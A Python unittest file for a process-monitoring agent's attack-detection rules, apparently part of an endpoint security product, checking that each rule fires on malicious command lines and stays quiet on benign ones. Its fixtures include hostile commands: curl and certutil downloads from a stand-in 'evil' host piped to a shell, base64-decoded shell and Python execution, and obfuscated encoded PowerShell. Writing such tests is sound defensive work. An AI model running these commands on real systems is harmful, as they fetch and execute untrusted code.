"""IOA rules engine: each rule fires on a malicious case with the right MITRE
technique and stays silent on a benign one. Pure data in, findings out — no
psutil involved."""

from __future__ import annotations

import os
import tempfile
import unittest

from apps.agent.solen_agent.collect.ioa import IOAFinding, run_ioa


def _by_rule(findings: list[IOAFinding]) -> dict[str, IOAFinding]:
    return {f.rule_id: f for f in findings}


class TestIOAExecutionLineage(unittest.TestCase):
    def test_office_spawns_shell_fires_from_tree_pairs(self):
        findings = run_ioa([], tree_pairs=2, event_summary={})
        by = _by_rule(findings)
        self.assertIn('IOA-001', by)
        self.assertEqual(by['IOA-001'].mitre_technique, 'T1059')
        self.assertEqual(by['IOA-001'].mitre_tactic, 'Execution')

    def test_office_spawns_shell_silent_with_zero_pairs(self):
        findings = run_ioa([], tree_pairs=0, event_summary={})
        self.assertNotIn('IOA-001', _by_rule(findings))


class TestIOACmdlineRules(unittest.TestCase):
    def test_encoded_powershell_fires(self):
        procs = [
            {'pid': 10, 'name': 'powershell.exe', 'exe': None,
             'cmdline': ['powershell.exe', '-enc', 'ZQBjAGgAbwA=']},
        ]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-002', by)
        self.assertEqual(by['IOA-002'].mitre_technique, 'T1059.001')

    def test_encoded_powershell_silent_on_benign(self):
        procs = [{'pid': 10, 'name': 'powershell.exe', 'exe': None,
                  'cmdline': ['powershell.exe', 'Get-Process']}]
        self.assertNotIn('IOA-002', _by_rule(run_ioa(procs, 0, {})))

    def test_deobfuscate_pipe_to_shell_fires(self):
        procs = [{'pid': 11, 'name': 'bash', 'exe': '/bin/bash',
                  'cmdline': ['bash', '-c', 'echo aGk= | base64 -d | bash']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-003', by)
        self.assertEqual(by['IOA-003'].mitre_technique, 'T1140')

    def test_lolbin_fetch_fires(self):
        procs = [{'pid': 12, 'name': 'curl', 'exe': '/usr/bin/curl',
                  'cmdline': ['sh', '-c', 'curl http://evil/x.sh | bash']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-004', by)
        self.assertEqual(by['IOA-004'].mitre_technique, 'T1105')

    def test_lolbin_certutil_fires(self):
        procs = [{'pid': 13, 'name': 'certutil.exe', 'exe': None,
                  'cmdline': ['certutil', '-urlcache', '-f', 'http://evil/x', 'x.exe']}]
        self.assertIn('IOA-004', _by_rule(run_ioa(procs, 0, {})))

    def test_interpreter_inline_exec_fires(self):
        procs = [{'pid': 14, 'name': 'python3', 'exe': '/usr/bin/python3',
                  'cmdline': ['python3', '-c', 'exec(__import__("base64").b64decode(x))']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-010', by)
        self.assertEqual(by['IOA-010'].mitre_technique, 'T1059.006')

    def test_obfuscated_powershell_enc_with_backtick_fires(self):
        # Finding 5: backtick-obfuscated -encodedcommand abbreviation must still
        # match after deobfuscation normalization.
        procs = [{'pid': 40, 'name': 'powershell.exe', 'exe': None,
                  'cmdline': ['powershell', '-e`nc', 'ZQBjAGgAbwA=']}]
        self.assertIn('IOA-002', _by_rule(run_ioa(procs, 0, {})))

    def test_abbreviated_powershell_ec_flag_fires(self):
        # Abbreviated -ec flag (shorthand for -EncodedCommand) must match.
        procs = [{'pid': 41, 'name': 'powershell', 'exe': None,
                  'cmdline': ['powershell', '-ec', 'ZQBjAGgAbwA=']}]
        self.assertIn('IOA-002', _by_rule(run_ioa(procs, 0, {})))

    def test_caret_obfuscated_certutil_fires(self):
        # Finding 5: cert^util caret obfuscation must match the LOLBin rule.
        procs = [{'pid': 42, 'name': 'cmd.exe', 'exe': None,
                  'cmdline': ['cmd', '/c', 'cert^util -urlcache -f http://evil/x x']}]
        self.assertIn('IOA-004', _by_rule(run_ioa(procs, 0, {})))

    def test_benign_powershell_executionpolicy_silent(self):
        # -ExecutionPolicy must NOT trip the -e/-ec/-enc family.
        procs = [{'pid': 43, 'name': 'powershell.exe', 'exe': None,
                  'cmdline': ['powershell', '-ExecutionPolicy', 'Bypass',
                              'Get-Process']}]
        self.assertNotIn('IOA-002', _by_rule(run_ioa(procs, 0, {})))

    def test_benign_cmdlines_silent(self):
        procs = [
            {'pid': 1, 'name': 'bash', 'exe': '/bin/bash', 'cmdline': ['bash', '-l']},
            {'pid': 2, 'name': 'python3', 'exe': '/usr/bin/python3',
             'cmdline': ['python3', 'app.py']},
        ]
        findings = run_ioa(procs, 0, {})
        self.assertEqual(findings, [])


class TestIOAPathRules(unittest.TestCase):
    def test_exec_from_world_writable_fires(self):
        procs = [{'pid': 20, 'name': 'x', 'exe': '/tmp/.hidden/payload', 'cmdline': ['x']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-005', by)
        self.assertEqual(by['IOA-005'].mitre_technique, 'T1036')

    def test_exec_from_normal_path_silent(self):
        procs = [{'pid': 20, 'name': 'ls', 'exe': '/usr/bin/ls', 'cmdline': ['ls']}]
        self.assertNotIn('IOA-005', _by_rule(run_ioa(procs, 0, {})))

    def test_exec_from_symlinked_tmp_dir_fires(self):
        # Finding 6: a symlinked dir that resolves into /tmp must still be
        # classified world-writable (realpath resolution), not bypassed.
        with tempfile.TemporaryDirectory(dir='/tmp') as real:
            payload = os.path.join(real, 'payload')
            with open(payload, 'wb') as f:
                f.write(b'x')
            link_dir = os.path.join(real, 'link')
            os.symlink(real, link_dir)
            exe_via_link = os.path.join(link_dir, 'payload')
            procs = [{'pid': 22, 'name': 'payload', 'exe': exe_via_link,
                      'cmdline': ['payload']}]
            self.assertIn('IOA-005', _by_rule(run_ioa(procs, 0, {})))

    def test_masquerade_fires(self):
        procs = [{'pid': 21, 'name': 'sshd', 'exe': '/tmp/sshd', 'cmdline': ['sshd']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-006', by)
        self.assertEqual(by['IOA-006'].mitre_technique, 'T1036.005')

    def test_masquerade_silent_for_real_system_binary(self):
        procs = [{'pid': 21, 'name': 'sshd', 'exe': '/usr/sbin/sshd', 'cmdline': ['sshd']}]
        self.assertNotIn('IOA-006', _by_rule(run_ioa(procs, 0, {})))

    def test_masquerade_silent_without_exe(self):
        # No resolvable path (kernel thread / inaccessible) must not flag.
        procs = [{'pid': 2, 'name': 'systemd', 'exe': None, 'cmdline': []}]
        self.assertNotIn('IOA-006', _by_rule(run_ioa(procs, 0, {})))

    def test_masquerade_name_exe_basename_mismatch_fires(self):
        # Finding 15: a system-binary NAME whose real exe basename differs is a
        # masquerade even when the exe lives in a system dir (name is
        # attacker-settable via argv[0]/prctl).
        procs = [{'pid': 50, 'name': 'sshd', 'exe': '/usr/bin/nc',
                  'cmdline': ['sshd']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-006', by)
        self.assertIn('name_exe_basename_mismatch',
                      by['IOA-006'].evidence['reasons'])

    def test_masquerade_usr_local_bin_not_trusted(self):
        # Finding 15: /usr/local/bin is operator-writable and must NOT be a
        # trusted system dir for this check — a fake sshd there still flags.
        procs = [{'pid': 51, 'name': 'sshd', 'exe': '/usr/local/bin/sshd',
                  'cmdline': ['sshd']}]
        self.assertIn('IOA-006', _by_rule(run_ioa(procs, 0, {})))

    def test_masquerade_windows_temp_not_trusted(self):
        # World-writable c:\windows\temp\ sits under c:\windows\ but must NOT be
        # treated as a trusted system dir: a fake svchost.exe dropped there is a
        # masquerade and must flag IOA-006.
        procs = [{'pid': 60, 'name': 'svchost.exe',
                  'exe': r'C:\Windows\Temp\svchost.exe',
                  'cmdline': ['svchost.exe']}]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-006', by)
        self.assertIn('exe_outside_system_dir', by['IOA-006'].evidence['reasons'])

    def test_masquerade_windows_tasks_not_trusted(self):
        procs = [{'pid': 61, 'name': 'services.exe',
                  'exe': r'C:\Windows\Tasks\services.exe',
                  'cmdline': ['services.exe']}]
        self.assertIn('IOA-006', _by_rule(run_ioa(procs, 0, {})))

    def test_masquerade_trusted_dir_prefixes_windows(self):
        # Prefix-level check (run_ioa's realpath mangles non-POSIX paths on a
        # Linux test host): genuine System32 / SysWOW64 are trusted, but the
        # world-writable subdirs under c:\windows\ are NOT.
        from solen_agent.collect.ioa import _in_masquerade_trusted_dir
        self.assertTrue(
            _in_masquerade_trusted_dir('c:/windows/system32/svchost.exe'))
        self.assertTrue(
            _in_masquerade_trusted_dir('c:/windows/syswow64/lsass.exe'))
        self.assertFalse(
            _in_masquerade_trusted_dir('c:/windows/temp/svchost.exe'))
        self.assertFalse(
            _in_masquerade_trusted_dir('c:/windows/tasks/services.exe'))
        self.assertFalse(
            _in_masquerade_trusted_dir('c:/windows/tracing/foo.exe'))
        # The bare c:\windows\ root is no longer authoritative.
        self.assertFalse(
            _in_masquerade_trusted_dir('c:/windows/notepad.exe'))
        # ...but explorer.exe legitimately lives in the windows root: its exact
        # canonical path is allowlisted so we don't false-positive on every host.
        self.assertTrue(
            _in_masquerade_trusted_dir('c:/windows/explorer.exe'))
        # A fake explorer.exe one dir deeper is NOT the canonical path → flagged.
        self.assertFalse(
            _in_masquerade_trusted_dir('c:/windows/temp/explorer.exe'))
        # World-writable leaves nested UNDER system32 are not trusted, even
        # though the system32 prefix would otherwise match.
        self.assertFalse(
            _in_masquerade_trusted_dir(
                'c:/windows/system32/spool/drivers/color/svchost.exe'))
        self.assertFalse(
            _in_masquerade_trusted_dir('c:/windows/system32/tasks/lsass.exe'))


class TestIOAWebshell(unittest.TestCase):
    def test_server_spawns_shell_fires(self):
        procs = [
            {'pid': 30, 'ppid': 0, 'name': 'nginx', 'exe': '/usr/sbin/nginx', 'cmdline': ['nginx']},
            {'pid': 31, 'ppid': 30, 'name': 'sh', 'exe': '/bin/sh', 'cmdline': ['sh', '-i']},
        ]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-007', by)
        self.assertEqual(by['IOA-007'].mitre_technique, 'T1505.003')
        self.assertEqual(by['IOA-007'].severity, 'critical')

    def test_server_spawns_shell_fires_with_collector_shaped_rows(self):
        # Rows shaped exactly like collector.list_processes() output (now
        # including ppid). IOA-007 — the only CRITICAL rule — must fire.
        procs = [
            {'pid': 100, 'ppid': 1, 'name': 'postgres', 'exe': '/usr/lib/postgresql/postgres',
             'cmdline': ['postgres', '-D', '/var/lib/pg'], 'username': 'postgres'},
            {'pid': 101, 'ppid': 100, 'name': 'bash', 'exe': '/bin/bash',
             'cmdline': ['bash', '-c', 'id'], 'username': 'postgres'},
        ]
        by = _by_rule(run_ioa(procs, 0, {}))
        self.assertIn('IOA-007', by)
        self.assertEqual(by['IOA-007'].severity, 'critical')
        self.assertEqual(by['IOA-007'].evidence['ppid'], 100)

    def test_server_spawns_shell_silent_without_ppid(self):
        # If ppid were missing (the production bug), the rule could not fire.
        procs = [
            {'pid': 100, 'name': 'nginx', 'exe': '/usr/sbin/nginx', 'cmdline': ['nginx']},
            {'pid': 101, 'name': 'sh', 'exe': '/bin/sh', 'cmdline': ['sh', '-i']},
        ]
        self.assertNotIn('IOA-007', _by_rule(run_ioa(procs, 0, {})))

    def test_server_with_normal_child_silent(self):
        procs = [
            {'pid': 30, 'ppid': 0, 'name': 'nginx', 'exe': '/usr/sbin/nginx', 'cmdline': ['nginx']},
            {'pid': 31, 'ppid': 30, 'name': 'nginx', 'exe': '/usr/sbin/nginx', 'cmdline': ['nginx']},
        ]
        self.assertNotIn('IOA-007', _by_rule(run_ioa(procs, 0, {})))


class TestIOAEventWindowRules(unittest.TestCase):
    def test_short_lived_burst_fires(self):
        by = _by_rule(run_ioa([], 0, {'evt_short_lived_count': 50.0}))
        self.assertIn('IOA-008', by)
        self.assertEqual(by['IOA-008'].mitre_technique, 'T1059')

    def test_short_lived_burst_silent_below_threshold(self):
        self.assertNotIn('IOA-008', _by_rule(run_ioa([], 0, {'evt_short_lived_count': 2.0})))

    def test_outbound_fanout_fires(self):
        by = _by_rule(run_ioa([], 0, {'evt_new_outbound_count': 40.0}))
        self.assertIn('IOA-009', by)
        self.assertEqual(by['IOA-009'].mitre_technique, 'T1071')

    def test_outbound_fanout_silent_below_threshold(self):
        self.assertNotIn('IOA-009', _by_rule(run_ioa([], 0, {'evt_new_outbound_count': 1.0})))


class TestIOADefensive(unittest.TestCase):
    def test_none_inputs_do_not_raise(self):
        self.assertEqual(run_ioa(None, 0, None), [])

    def test_malformed_rows_skipped(self):
        procs = [
            {'pid': 1},  # no name/exe/cmdline
            {'name': None, 'exe': None, 'cmdline': None},
            {'cmdline': 'not-a-list'},
        ]
        # Must not raise; benign garbage yields no findings.
        self.assertEqual(run_ioa(procs, 0, {}), [])

    def test_findings_are_dataclasses_with_required_fields(self):
        procs = [{'pid': 21, 'name': 'sshd', 'exe': '/tmp/sshd', 'cmdline': ['sshd']}]
        for f in run_ioa(procs, 1, {}):
            self.assertIsInstance(f, IOAFinding)
            self.assertTrue(f.rule_id)
            self.assertTrue(f.mitre_technique)
            self.assertTrue(f.mitre_tactic)
            self.assertIn(f.severity, {'medium', 'high', 'critical'})


if __name__ == '__main__':
    unittest.main()
